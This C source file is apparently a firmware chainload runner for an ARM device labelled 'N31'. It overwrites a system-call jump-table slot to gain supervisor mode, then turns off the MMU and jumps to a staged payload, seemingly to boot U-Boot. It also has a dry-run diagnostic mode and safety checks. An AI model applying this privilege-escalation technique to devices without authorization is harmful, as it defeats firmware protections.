/* Host-staged N31 chainload runner (DRY=1 or DRY=0).
 * Uses verified primitives from chainload.c.
 */
#include <stdint.h>
#include "chainload.h"

#define RESULTS_MAGIC 0x4c425043u /* 'CPBL' */
#define CANARY_VAL    0xc0ffee42u
#define CANARY_WORDS  1024u

struct runner_args {
    uint32_t results_addr;
    uint32_t stub_addr;
    uint32_t canary_addr;
    uint32_t stage_addr;
    uint32_t payload_size;
    uint32_t payload_crc;
    uint32_t dst_addr;
    uint32_t stack_top;
};

struct runner_result {
    uint32_t magic;
    uint32_t verdict;      /* 1 = dry pass, 0 = fail */
    uint32_t ret;          /* r0 out of magic svc */
    uint32_t old_slot;     /* jt[7] before */
    uint32_t after_slot;   /* jt[7] after restore */
    uint32_t img_size;
    uint32_t img_crc;
    uint32_t crc_after;
    uint32_t canary_ok;
    uint32_t clidr;
    uint32_t ccsidr0;
    uint32_t ccsidr1;
    uint32_t ccsidr2;
    uint32_t sctlr;
    uint32_t cpacr_before;
    uint32_t cpsr_svc;
    uint32_t sp_svc;
    uint32_t ttbr0;
    uint32_t vbar;
};

static volatile struct runner_args *s_args;
static volatile struct runner_result *s_res;

__attribute__((noinline))
static void takeover(void) {
    struct cl_cacheinfo ci;
    uint32_t cpsr, sctlr, cp_before, sp_val, ttbr0, vbar;

    __asm__ volatile("mrs %0, cpsr" : "=r"(cpsr));
    __asm__ volatile("cpsid if" ::: "memory");

    __asm__ volatile("mov %0, sp" : "=r"(sp_val));
    __asm__ volatile("mrc p15, 0, %0, c1, c0, 0" : "=r"(sctlr));
    __asm__ volatile("mrc p15, 0, %0, c1, c0, 2" : "=r"(cp_before));
    __asm__ volatile("mrc p15, 0, %0, c2, c0, 0" : "=r"(ttbr0));
    __asm__ volatile("mrc p15, 0, %0, c12, c0, 0" : "=r"(vbar));

    cl_dcache_flush_all(&ci);

#ifdef RUNNER_DRY
    s_res->cpsr_svc     = cpsr;
    s_res->sp_svc       = sp_val;
    s_res->sctlr        = sctlr;
    s_res->cpacr_before = cp_before;
    s_res->ttbr0        = ttbr0;
    s_res->vbar         = vbar;
    s_res->clidr        = ci.clidr;
    s_res->ccsidr0      = ci.ccsidr[0];
    s_res->ccsidr1      = ci.ccsidr[1];
    s_res->ccsidr2      = ci.ccsidr[2];
    s_res->canary_ok    = (*(volatile uint32_t *)s_args->canary_addr == CANARY_VAL) ? 1u : 0u;
    s_res->crc_after    = cl_crc32((const uint8_t *)(uintptr_t)s_args->stage_addr,
                                   s_args->payload_size);
    /* Restore original IRQ/FIQ mask bits */
    __asm__ volatile("msr cpsr_c, %0" :: "r"(cpsr) : "memory");
    return;
#else
    /* Snapshot args into locals before disabling MMU / switching SP */
    uint32_t dst_addr   = s_args->dst_addr;
    uint32_t stage_addr = s_args->stage_addr;
    uint32_t pay_size   = s_args->payload_size;
    uint32_t new_sp     = s_args->stack_top;

    (void)cl_cpacr_clear_d32();

    /* Switch to private stack outside destination range, then flush & MMU off */
    __asm__ volatile("mov sp, %0" :: "r"(new_sp) : "memory");
    cl_dcache_flush_all(&ci);
    cl_mmu_icache_off();

    /* Now MMU is OFF (physical == virtual): mask all VIC IRQs and detach USB cleanly */
    *(volatile uint32_t *)0x38e00014u = 0xffffffffu; /* VIC0 INTENCLEAR */
    *(volatile uint32_t *)0x38e01014u = 0xffffffffu; /* VIC1 INTENCLEAR */
    *(volatile uint32_t *)0x38400804u |= 2u;         /* DWC2 DCTL soft-disconnect (bit 1) */
    __asm__ volatile("dsb sy" ::: "memory");

    /* Small busy delay (~5 ms) so host sees clean USB disconnect before U-Boot reconnects */
    for (volatile uint32_t d = 0; d < 200000u; d++)
        ;

    cl_copy_and_jump(dst_addr, (const void *)(uintptr_t)stage_addr, pay_size);
#endif
}

__attribute__((section(".text.entry")))
uint32_t runner_main(struct runner_args *args) {
    s_args = args;
    s_res  = (volatile struct runner_result *)(uintptr_t)args->results_addr;

    for (uint32_t i = 0; i < sizeof(*s_res) / 4u; i++)
        ((volatile uint32_t *)s_res)[i] = 0;

    s_res->magic    = RESULTS_MAGIC;
    s_res->img_size = args->payload_size;
    s_res->img_crc  = cl_crc32((const uint8_t *)(uintptr_t)args->stage_addr,
                               args->payload_size);

    /* Fail closed if staged payload does not match host CRC32 */
    if (s_res->img_crc != args->payload_crc || args->payload_size < 0x1000u) {
        s_res->verdict = 0x10u;
        cl_flush_range(args->results_addr, sizeof(*s_res));
        return 0x10u;
    }

    /* Fail closed if staging/runner/stub/results/stack overlap destination [dst, dst+size) */
    uint32_t dst_end = args->dst_addr + args->payload_size;
    if (args->stage_addr < dst_end || args->stub_addr < dst_end ||
        args->results_addr < dst_end || args->canary_addr < dst_end ||
        args->stack_top < dst_end + 0x1000u ||
        (uint32_t)(uintptr_t)&runner_main < dst_end) {
        s_res->verdict = 0x11u;
        cl_flush_range(args->results_addr, sizeof(*s_res));
        return 0x11u;
    }

    /* Plant canary dirty lines */
    volatile uint32_t *can = (volatile uint32_t *)(uintptr_t)args->canary_addr;
    for (uint32_t i = 0; i < CANARY_WORDS; i++)
        can[i] = CANARY_VAL;

    /* Prepare escalation stub with LIVE jt[7] value */
    uint32_t orig = *(volatile uint32_t *)CL_SEL7_SLOT;
    s_res->old_slot = orig;
    cl_stub_prepare((uint32_t *)(uintptr_t)args->stub_addr, orig, takeover);
    cl_flush_range(args->stub_addr, CL_STUB_BYTES);

    /* Patch jt[7], invoke magic svc #70, restore & verify */
    *(volatile uint32_t *)CL_SEL7_SLOT = args->stub_addr;
    s_res->ret = cl_svc7_call(CL_CALL_MAGIC);
#ifdef RUNNER_DRY
    *(volatile uint32_t *)CL_SEL7_SLOT = orig;
    s_res->after_slot = *(volatile uint32_t *)CL_SEL7_SLOT;

    s_res->verdict = (s_res->after_slot == orig &&
                      s_res->canary_ok == 1u &&
                      s_res->crc_after == s_res->img_crc &&
                      s_res->ccsidr0 != 0xdeadbeefu &&
                      (s_res->cpsr_svc & 0x1fu) == 0x13u) ? 1u : 2u;
    cl_flush_range(args->results_addr, sizeof(*s_res));
    return s_res->verdict;
#else
    return 0xffu;
#endif
}
